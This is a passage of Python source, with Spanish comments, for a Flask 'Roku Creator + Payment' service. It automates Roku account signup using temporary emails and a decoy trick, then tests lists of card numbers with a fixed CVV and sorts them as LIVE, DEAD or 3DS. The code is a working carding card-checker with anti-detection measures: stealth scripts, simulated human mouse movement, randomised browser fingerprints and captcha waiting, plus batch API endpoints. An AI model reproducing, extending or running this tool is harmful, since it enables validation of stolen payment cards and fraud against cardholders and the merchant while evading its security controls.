                                                'input[data-cy="roku-pay-card-form-cvv-input"]'],
                                         FIXED_CVV, "CVV")
                    self._ensure_address_filled(page)

                    if not self._click_save_button(page):
                        continue

                    result = self._detect_payment_result(page, card_last4, timeout=25)
                    if result == 'ERROR_TEMP':
                        if self._modal_is_open(page):
                            self._close_modal_x(page)
                            self._human_delay(1.0, 2.0)
                        continue

                    final_status = result
                    break

                screenshot_b64 = None
                try:
                    ss = page.screenshot(full_page=True)
                    screenshot_b64 = base64.b64encode(ss).decode()
                    logger.info(f"📸 Screenshot ({len(screenshot_b64)} chars)")
                except Exception as e:
                    logger.warning(f"⚠️ Screenshot: {e}")

                self._cleanup(page, context, browser, playwright)

                status_map = {
                    'LIVE': ('LIVE', '✅ Tarjeta aprobada', 'Cuenta creada + tarjeta aprobada'),
                    'DEAD': ('DEAD', '❌ Tarjeta declinada', 'Tarjeta rechazada'),
                    '3DS': ('3DS', '🛡️ 3D Secure requerido', 'Requiere autenticación 3DS'),
                }
                mapped = status_map.get(final_status,
                    ('ERROR', '⚠️ Error', f'No se determinó resultado ({final_status})'))

                return {
                    'success': final_status in ('LIVE', 'DEAD', '3DS'),
                    'status': mapped[0],
                    'original_status': mapped[1],
                    'message': mapped[2],
                    'card': f"****{card_last4}",
                    'gate': 'Roku',
                    'amount': amount,
                    'email': email,
                    'signup_attempts': signup_attempt,
                    'response': {'screenshot': screenshot_b64, 'captcha_solved': None}
                }

            except Exception as e:
                logger.error(f"[check-card] Excepción intento {signup_attempt}: {e}")
                try: self._cleanup(page, context, browser, playwright)
                except: pass
                continue

        return {
            'success': False, 'status': 'ERROR',
            'original_status': '⚠️ Error',
            'message': f'Falló tras {MAX_SIGNUP_RETRIES} intentos de signup',
            'response': {}
        }

    def _human_settle(self, page, seconds=10):
        logger.info(f"⏸️ Settle humano {seconds}s...")
        start = time.time()
        vp = page.viewport_size or {'width': 1366, 'height': 768}
        while time.time() - start < seconds:
            try:
                tx = random.randint(150, vp['width'] - 150)
                ty = random.randint(150, vp['height'] - 150)
                self._human_move_to(page, tx, ty)
                self._human_delay(0.5, 1.0)
                if random.random() < 0.4:
                    page.mouse.wheel(0, random.randint(100, 300))
                    self._human_delay(0.3, 0.7)
            except: break

    # ---------- create_account (para /api/create-single y batch) ----------
    def _process_payment(self, page, cards=None):
        if cards is None: cards = CARD_INPUTS
        PP = self.PAYMENT_PAUSE
        logger.info("💰 Iniciando flujo de pago...")
        try: page.goto(ROKU_PAYMENT_URL, wait_until="networkidle", timeout=60000)
        except PlaywrightTimeout: pass
        self._human_settle(page, seconds=5)

        if self._detect_captcha_real(page):
            logger.warning("🚨 Captcha en payment, esperando...")
            start = time.time()
            while time.time() - start < CAPTCHA_WAIT:
                time.sleep(2)
                if not self._detect_captcha_real(page): break

        if not self._open_card_panel_normal(page): return False
        self._human_delay(PP, PP * 1.5)

        has_live = False
        last_exp = None
        results = []
        for idx, card_line in enumerate(cards):
            parts = card_line.split('|')
            if len(parts) < 4: continue
            card_number, exp_month, exp_year = parts[0], parts[1], parts[2]
            if len(exp_year) == 3: exp_year = "2030"
            exp_date = f"{exp_month}/{exp_year}"
            card_last4 = card_number[-4:]
            logger.info(f"   💳 Tarjeta {idx+1}/{len(cards)}: ****{card_last4}")

            final_result = 'UNKNOWN'
            for attempt in range(1, MAX_RETRIES_PER_CARD + 1):
                try:
                    if attempt > 1:
                        self._reload_and_reopen_panel(page, has_live)
                        self._human_delay(PP, PP * 1.5)
                    elif idx > 0:
                        if self._modal_is_open(page):
                            self._close_modal_x(page)
                            self._human_delay(1.5, 2.5)
                        if has_live: self._click_replace_payment_method(page)
                        else: self._open_card_panel_normal(page)
                        self._human_delay(PP, PP * 1.5)

                    if not self._fill_card_number_smart(page, card_number): continue
                    if idx == 0 or exp_date != last_exp:
                        if self._fill_mui_input(page, ['input#roku-pay-card-form-expiration'], exp_date, "Fecha exp"):
                            last_exp = exp_date
                    self._fill_mui_input(page, ['input#roku-pay-card-form-cvv'], FIXED_CVV, "CVV")
                    self._ensure_address_filled(page)
                    if not self._click_save_button(page): continue
                    result = self._detect_payment_result(page, card_last4, timeout=25)
                    if result == 'ERROR_TEMP':
                        if self._modal_is_open(page):
                            self._close_modal_x(page)
                            self._human_delay(1.0, 2.0)
                        continue
                    if result == 'LIVE': has_live = True; final_result = 'LIVE'
                    elif result == 'DEAD': self._close_modal_x(page); final_result = 'DEAD'
                    elif result == '3DS': self._close_modal_x(page); final_result = '3DS'
                    else: self._close_modal_x(page); final_result = 'UNKNOWN'
                    break
                except Exception as e:
                    logger.error(f"      ❌ Error intento {attempt}: {e}")
                    try: self._close_modal_x(page)
                    except: pass
                    continue
            results.append({'card': f"****{card_last4}", 'status': final_result})
            self._human_delay(PP, PP * 1.5)

        logger.info("=" * 60)
        for r in results: logger.info(f"   {r['card']} → {r['status']}")
        logger.info("=" * 60)
        return True

    def create_account(self, cards=None):
        if cards is None: cards = CARD_INPUTS

        for signup_attempt in range(1, MAX_SIGNUP_RETRIES + 1):
            logger.info(f"═══ Intento {signup_attempt}/{MAX_SIGNUP_RETRIES} ═══")
            email_client = TempEmailGuerrilla()
            email = email_client.create()
            if not email: time.sleep(3); continue

            playwright = browser = context = page = None
            try:
                playwright = sync_playwright().start()
                browser = playwright.firefox.launch(
                    headless=self.headless,
                    firefox_user_prefs={
                        "network.cookie.cookieBehavior": 0,
                        "privacy.trackingprotection.enabled": False,
                        "dom.security.https_only_mode": False,
                        "privacy.resistFingerprinting": False,
                        "webgl.disabled": False,
                        "media.peerconnection.enabled": False,
                        "beacon.enabled": False,
                        "toolkit.telemetry.enabled": False,
                    }
                )
                context = browser.new_context(
                    user_agent=self._random_user_agent(),
                    viewport=self._random_viewport(),
                    locale='es-MX',
                    timezone_id='America/Mexico_City',
                    extra_http_headers={
                        'Accept-Language': 'es-MX,es;q=0.9,en-US;q=0.8,en;q=0.7',
                        'DNT': '1',
                    }
                )
                context.add_init_script(self._stealth_js())
                page = context.new_page()

                page.goto(self.url, wait_until='domcontentloaded', timeout=60000)
                self._human_delay(2.0, 4.0)
                self._warmup(page, seconds=8)

                url_before = page.url

                # 🔥 TRUCO: registrar con decoy→real (o fallback)
                registered = self._register_with_decoy(page, email)
                if not registered:
                    logger.warning(f"⚠️ Intento {signup_attempt}: registro no completado → reintentando")
                    self._cleanup(page, context, browser, playwright)
                    self._human_delay(5, 10)
                    continue

                url_changed = False
                try:
                    page.wait_for_url(lambda url: url != url_before, timeout=30000, wait_until="domcontentloaded")
                    url_changed = True
                except PlaywrightTimeout: pass

                if url_changed and not self._detect_captcha_real(page):
                    self._human_settle(page, seconds=10)
                    ok = self._process_payment(page, cards)
                    self._cleanup(page, context, browser, playwright)
                    return {
                        'success': ok, 'status': 'SUCCESS' if ok else 'ERROR',
                        'message': f'Registro OK (intento {signup_attempt})',
                        'email': email, 'signup_attempts': signup_attempt,
                        'timestamp': datetime.now().isoformat()
                    }

                self._cleanup(page, context, browser, playwright)
                self._human_delay(5, 10)

            except Exception as e:
                logger.error(f"❌ Excepción: {e}")
                try: self._cleanup(page, context, browser, playwright)
                except: pass

        return {
            'success': False, 'status': 'ERROR',
            'message': f'Falló tras {MAX_SIGNUP_RETRIES} intentos',
            'email': None, 'signup_attempts': MAX_SIGNUP_RETRIES,
            'timestamp': datetime.now().isoformat()
        }


# ================================================================
# WORKER & ENDPOINTS
# ================================================================
def process_batch_worker(quantity, stop_on_success):
    global checking_status
    checker = RokuSignupChecker(headless=HEADLESS)
    for i in range(quantity):
        if not checking_status['active']: break
        checking_status['current'] = f"Cuenta {i+1}/{quantity}"
        result = checker.create_account()
        item = {
            'id': i+1, 'email': result.get('email',''),
            'status': result.get('status','ERROR'),
            'message': result.get('message',''),
            'success': result.get('success',False),
            'signup_attempts': result.get('signup_attempts', 0),
            'timestamp': datetime.now().isoformat()
        }
        checking_status['results'].append(item)
        checking_status['processed'] += 1
        if result.get('status') == 'SUCCESS':
            checking_status['success'] += 1
            if stop_on_success: checking_status['active'] = False; break
        else:
            checking_status['error'] += 1
        time.sleep(random.uniform(10, 20))
    checking_status['active'] = False


@app.route('/')
def index():
    return jsonify({
        "status": "online", "service": "Roku Creator + Payment (anti-detección + decoy)",
        "version": "3.1", "engine": "firefox",
        "decoy_email": DECOY_EMAIL,
        "endpoints": {
            "check_card": "/api/check-card (POST)",
            "create_single": "/api/create-single (POST)",
            "create_batch": "/api/create-batch (POST)",
            "status": "/api/status", "results": "/api/results"
        }
    })


@app.route('/api/health', methods=['GET'])
def health_check():
    return jsonify({'status': 'online', 'version': '3.1', 'engine': 'firefox',
                    'decoy_email': DECOY_EMAIL,
                    'timestamp': datetime.now().isoformat()})


@app.route('/api/status', methods=['GET'])
def get_status():
    return jsonify({
        'active': checking_status['active'],
        'processed': checking_status['processed'],
        'success': checking_status['success'],
        'error': checking_status['error'],
        'current': checking_status['current'],
        'total': len(checking_status['results'])
    })


@app.route('/api/check-card', methods=['POST'])
def check_card():
    data = request.json or {}
    card = (data.get('card') or '').strip()
    amount = data.get('amount', '50')

    if not card or '|' not in card:
        return jsonify({'success': False, 'status': 'ERROR',
                        'original_status': '⚠️ Error',
                        'message': 'Formato inválido', 'response': {}}), 400

    parts = card.split('|')
    if len(parts) < 4:
        return jsonify({'success': False, 'status': 'ERROR',
                        'original_status': '⚠️ Error',
                        'message': 'Formato inválido', 'response': {}}), 400

    logger.info(f"🌐 [check-card] Recibida ****{parts[0][-4:]}")
    try:
        checker = RokuSignupChecker(headless=HEADLESS)
        return jsonify(checker.check_single_card(card, amount))
    except Exception as e:
        logger.error(f"❌ [check-card] Excepción: {e}")
        return jsonify({'success': False, 'status': 'ERROR',
                        'original_status': '⚠️ Error',
                        'message': f'Excepción: {str(e)[:200]}', 'response': {}}), 500


@app.route('/api/create-single', methods=['POST'])
def create_single():
    if checking_status['active']:
        return jsonify({'success': False, 'message': 'Lote en progreso'}), 400
    data = request.json or {}
    cards = data.get('cards')
    checker = RokuSignupChecker(headless=HEADLESS)
    return jsonify(checker.create_account(cards))


@app.route('/api/create-batch', methods=['POST'])
def create_batch():
    global checking_status
    if checking_status['active']:
        return jsonify({'error': 'Lote en progreso'}), 400
    data = request.json or {}
    quantity = int(data.get('quantity', 1))
    stop_on_success = bool(data.get('stop_on_success', False))
    if quantity < 1: return jsonify({'error': 'Cantidad >= 1'}), 400
    checking_status = {'active': True, 'processed': 0, 'success': 0, 'error': 0,
                       'current': '', 'results': [], 'thread': None,
                       'stop_on_success': stop_on_success}
    thread = threading.Thread(target=process_batch_worker, args=(quantity, stop_on_success))
    thread.daemon = True
    thread.start()
    checking_status['thread'] = thread
    return jsonify({'success': True, 'quantity': quantity})


@app.route('/api/results', methods=['GET'])
def get_results():
    return jsonify({
        'results': checking_status['results'][-100:],
        'stats': {'total': len(checking_status['results']),
                  'success': checking_status['success'],
                  'error': checking_status['error']}
    })


@app.route('/api/cancel', methods=['POST'])
def cancel_batch():
    global checking_status
    checking_status['active'] = False
    return jsonify({'success': True})


if __name__ == '__main__':
    port = int(os.environ.get('PORT', 8080))
    debug = os.environ.get('FLASK_ENV', 'production') == 'development'
    logger.info(f"🚀 Servidor v3.1 puerto {port} | Headless: {HEADLESS} | Motor: FIREFOX")
    logger.info(f"🛡️ Anti-detección: stealth JS + Bezier mouse + warm-up")
    logger.info(f"🎭 Truco decoy: {DECOY_EMAIL} (espera error máx {DECOY_ERROR_TIMEOUT}s)")
    app.run(host='0.0.0.0', port=port, debug=debug)